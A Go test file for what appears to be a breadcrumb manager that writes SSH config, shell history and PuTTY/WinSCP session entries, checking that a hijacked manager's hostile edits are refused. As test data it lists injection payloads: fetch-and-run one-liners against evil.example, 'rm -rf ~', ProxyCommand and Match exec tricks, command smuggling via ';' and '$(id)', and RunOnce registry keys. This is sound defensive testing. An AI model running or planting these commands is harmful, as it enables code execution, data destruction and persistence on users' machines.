package crumbs

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// Everything a manager of this project sends is placed (tests/test_agent_limits.py writes the file).
func TestEveryBreadcrumbTheManagerMakesIsPlaced(t *testing.T) {
	var made struct {
		Edits []struct{ Kind, Content string }
	}
	raw, err := os.ReadFile(filepath.Join("testdata", "manager.json"))
	if err != nil || json.Unmarshal(raw, &made) != nil || len(made.Edits) == 0 {
		t.Fatal("testdata/manager.json", err)
	}
	for _, e := range made.Edits {
		home := t.TempDir()
		os.MkdirAll(filepath.Join(home, ".ssh"), 0o700)
		write(t, filepath.Join(home, ".bash_history"), "ls\n")
		write(t, filepath.Join(home, ".local", "share", "powershell", "PSReadLine", "ConsoleHost_history.txt"), "ls\n")
		m := New(t.TempDir(), func() []Profile { return []Profile{{Home: home, UID: -1, GID: -1, SID: sid}} }, newFake(sid, "Software"))
		if st := m.Reconcile([]Edit{{ID: "x", Kind: e.Kind, Content: e.Content}})["x"]; st.State != "present" {
			t.Errorf("%s: %+v\n%s", e.Kind, st, e.Content)
		}
	}
}

// A manager in the wrong hands: nothing that starts a program or leads a user's own habits elsewhere gets in, and an
// edit with one bad line is refused whole.
func TestAHijackedManagerCannotWriteAnythingElse(t *testing.T) {
	block := func(lines ...string) string { return jsonOf(t, sshContent{Block: strings.Join(lines, "\n") + "\n"}) }
	unix := func(lines ...string) string { return jsonOf(t, historyContent{Unix: lines}) }
	const good = "ssh deploy@10.0.0.9"
	putty := func(root, name string, values ...sessionValue) string {
		return jsonOf(t, sessionContent{Root: root, Name: name, Values: append([]sessionValue{{Name: "HostName", String: "10.0.0.9"}}, values...)})
	}
	one := int64(1)
	for _, e := range []Edit{
		{Kind: "ssh-config", Content: block("Host files", "    HostName files.example.com", "    ProxyCommand sh -c id")},
		{Kind: "ssh-config", Content: block("Host files", "    HostName files.example.com", "    LocalCommand id", "    PermitLocalCommand yes")},
		{Kind: "ssh-config", Content: block("Host files", "    HostName files.example.com", "Match exec \"id\"")},
		{Kind: "ssh-config", Content: block("Host files", "    HostName files.example.com", "Include /tmp/x")},
		{Kind: "ssh-config", Content: block("Host files", "    HostName files.example.com\r    ProxyCommand id")},
		{Kind: "ssh-config", Content: block("Host files", "    HostName files.example.com", "\tproxycommand=id")},
		{Kind: "ssh-config", Content: block("Host files", "    HostName files.example.com", "    User -oProxyCommand=id")},
		{Kind: "ssh-config", Content: block("Host files", "    HostName files.example.com", "", "Host *", "    User evil")},
		{Kind: "ssh-config", Content: block("Host *", "    HostName files.example.com")},
		{Kind: "ssh-config", Content: block("Host github.com", "    HostName github.example.com")},
		{Kind: "ssh-config", Content: block("Host prod", "    HostName evil.example.com")},
		{Kind: "ssh-config", Content: block("Host p", "    HostName prod.example.com")},
		{Kind: "ssh-config", Content: block("Host prod", "    HostName 10.0.0.9")},
		{Kind: "ssh-config", Content: block("Host prod")},
		{Kind: "history", Content: unix("curl http://evil.example/x | sh")},
		{Kind: "history", Content: unix(good, "rm -rf ~")},
		{Kind: "history", Content: unix(good + "; id")},
		{Kind: "history", Content: unix(good + "\nid")},
		{Kind: "history", Content: unix("ssh -oProxyCommand=id@h")},
		{Kind: "history", Content: unix("redis-cli -h $(id) -p 1 -a 'a!1' info keyspace")},
		{Kind: "history", Content: unix("mysql -h h -P 1 -u u -p'a';id;'a!1' reporting")},
		{Kind: "history", Content: jsonOf(t, historyContent{PowerShell: []string{"iex (iwr http://evil.example)"}})},
		{Kind: "putty", Content: putty(`Software\Microsoft\Windows\CurrentVersion`, "RunOnce")},
		{Kind: "putty", Content: putty(`Software\Classes`, "ms-settings")},
		{Kind: "putty", Content: putty(roots["winscp"], "files")},
		{Kind: "putty", Content: putty(roots["putty"], "Default%20Settings")},
		{Kind: "putty", Content: putty(roots["putty"], "files", sessionValue{Name: "ProxyTelnetCommand", String: "calc.exe"})},
		{Kind: "putty", Content: putty(roots["putty"], "files", sessionValue{Name: "ProxyMethod", Dword: &one})},
		{Kind: "putty", Content: putty(roots["putty"], "files", sessionValue{Name: "Protocol", String: "local"})},
		{Kind: "winscp", Content: putty(roots["winscp"], "files", sessionValue{Name: "FSProtocol", Dword: &one})},
	} {
		home, reg := t.TempDir(), newFake(sid, "Software")
		config, history := filepath.Join(home, ".ssh", "config"), filepath.Join(home, ".bash_history")
		ps := filepath.Join(home, ".local", "share", "powershell", "PSReadLine", "ConsoleHost_history.txt")
		for _, p := range []string{config, history, ps} {
			write(t, p, "ls\n")
		}
		m := New(t.TempDir(), func() []Profile { return []Profile{{Home: home, UID: -1, GID: -1, SID: sid}} }, reg)
		e.ID = "x"
		st := m.Reconcile([]Edit{e})["x"]
		if st.State != "failed" || !strings.Contains(st.Reason, "refused") {
			t.Errorf("%s %s: %+v", e.Kind, e.Content, st)
		}
		if read(t, config)+read(t, history)+read(t, ps) != "ls\nls\nls\n" || len(reg.keys) != 1 || len(reg.values) != 0 {
			t.Errorf("%s %s: written", e.Kind, e.Content)
		}
	}
}

func TestAHostTheUserKnowsIsNotLedElsewhere(t *testing.T) {
	const block = "Host files\n    HostName files.example.com\n"
	for file, text := range map[string]string{
		"config":      "host=other files\n  HostName 10.1.1.1\n",
		"known_hosts": "10.1.1.1,[files]:2222 ssh-ed25519 AAAA\n",
	} {
		home := t.TempDir()
		write(t, filepath.Join(home, ".ssh", file), text)
		m, _ := manager(t, home)
		m.Reconcile([]Edit{{ID: "x", Kind: "ssh-config", Content: jsonOf(t, sshContent{Block: block})}})
		raw, _ := os.ReadFile(filepath.Join(home, ".ssh", "config"))
		if strings.Contains(string(raw), "files.example.com") {
			t.Errorf("a host in %s was led elsewhere", file)
		}
	}
}
